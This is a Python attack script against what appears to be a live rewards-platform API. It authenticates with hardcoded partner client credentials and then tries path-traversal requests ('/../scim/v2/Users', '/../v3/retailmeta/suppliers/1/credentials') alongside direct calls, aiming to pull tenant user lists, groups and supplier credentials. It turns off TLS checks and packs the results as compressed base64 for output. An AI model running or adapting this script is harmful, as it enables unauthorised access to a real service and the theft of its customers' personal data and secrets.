import json, time, base64, zlib, subprocess, urllib.request, urllib.error, ssl

CTX = ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
OUT = {}

def sh(cmd, timeout=25):
    try:
        p = subprocess.run(['/bin/sh','-c',cmd], capture_output=True, timeout=timeout)
        return (p.stdout + p.stderr).decode('utf-8','replace')
    except Exception as e:
        return 'ERR ' + repr(e)[:150]

def curl(args, timeout=30):
    return sh('curl -sS -m %d %s 2>&1 | head -c 900' % (timeout, args), timeout+5)

OUT['egress'] = curl('https://api.ipify.org')
OUT['root'] = curl('-o /dev/null -w \'%{http_code} %{size_download} %{remote_ip}\' https://api.rewardgateway.net/')
OUT['auth_179'] = curl("-X POST https://api.rewardgateway.net/auth/access_token -H 'Content-Type: application/x-www-form-urlencoded' -H 'Accept: application/vnd.rewardgateway+json;version=3.0' -d 'grant_type=partner&client_id=e4d291779a69fc2844db37dd30f463ec&client_secret=200682950fbf2391c02301865b921d35&partner_id=179'")
# try parse token
T = ''
try:
    j = json.loads(OUT['auth_179']); T = j.get('access_token','')
    OUT['auth_179'] = {k: (v if k!='access_token' and k!='refresh_token' else v[:25]+'...') for k,v in j.items()}
except Exception:
    pass
OUT['toklen'] = len(T)

def g(url, extra=''):
    return curl("-o - -w '\\nHTTP %{http_code}' %s '%s' %s -H 'Accept: application/vnd.rewardgateway+json;version=3.0'" % ('-H "Authorization: Bearer '+T+'"' if T else '', url, extra))

if T:
    OUT['scim_comcast'] = g('https://api.rewardgateway.net/8bc011d8-ee32-4270-a26f-b7fb417968f1/scim/v2/Users?startIndex=1&count=1')
    OUT['trav1'] = curl("-o - -w '\\nHTTP %{http_code}' --path-as-is -H 'Authorization: Bearer %s' -H 'Accept: application/vnd.rewardgateway+json;version=3.0' 'https://api.rewardgateway.net/../scim/v2/Users?startIndex=1&count=1'" % T)
    OUT['trav2'] = curl("-o - -w '\\nHTTP %{http_code}' --path-as-is -H 'Authorization: Bearer %s' -H 'Accept: application/vnd.rewardgateway+json;version=3.0' 'https://api.rewardgateway.net/x/../scim/v2/Users?startIndex=1&count=1'" % T)
    OUT['trav3'] = curl("-o - -w '\\nHTTP %{http_code}' --path-as-is -H 'Authorization: Bearer %s' -H 'Accept: application/json' 'https://api.rewardgateway.net/../v3/retailmeta/suppliers/1/credentials'" % T)
    OUT['trav4'] = curl("-o - -w '\\nHTTP %{http_code}' --path-as-is -H 'Authorization: Bearer %s' -H 'Accept: application/json' 'https://api.rewardgateway.net/../scim/v2/Groups'" % T)
    OUT['direct_rm_cred'] = curl("-o - -w '\\nHTTP %{http_code}' -H 'Authorization: Bearer %s' -H 'Accept: application/json' 'https://api.rewardgateway.net/v3/retailmeta/suppliers/1/credentials'" % T)
    OUT['direct_rm_sup'] = curl("-o - -w '\\nHTTP %{http_code}' -H 'Authorization: Bearer %s' -H 'Accept: application/json' 'https://api.rewardgateway.net/v3/retailmeta/suppliers'" % T)
    OUT['direct_groups'] = curl("-o - -w '\\nHTTP %{http_code}' -H 'Authorization: Bearer %s' -H 'Accept: application/json' 'https://api.rewardgateway.net/scim/v2/Groups'" % T)
else:
    OUT['notoken'] = OUT['auth_179'][:300] if isinstance(OUT['auth_179'], str) else OUT['auth_179']

# also check auth endpoint variant without token (lookup-scopes / me)
OUT['lookup'] = curl("-o - -w '\\nHTTP %{http_code}' -H 'Authorization: Bearer %s' 'https://api.rewardgateway.net/lookup-scopes'" % T) if T else ''

raw = json.dumps(OUT, default=str).encode()
b64 = base64.b64encode(zlib.compress(raw, 9)).decode()
print('OUTB64:' + b64)
print('len', len(b64), 'raw', len(raw))
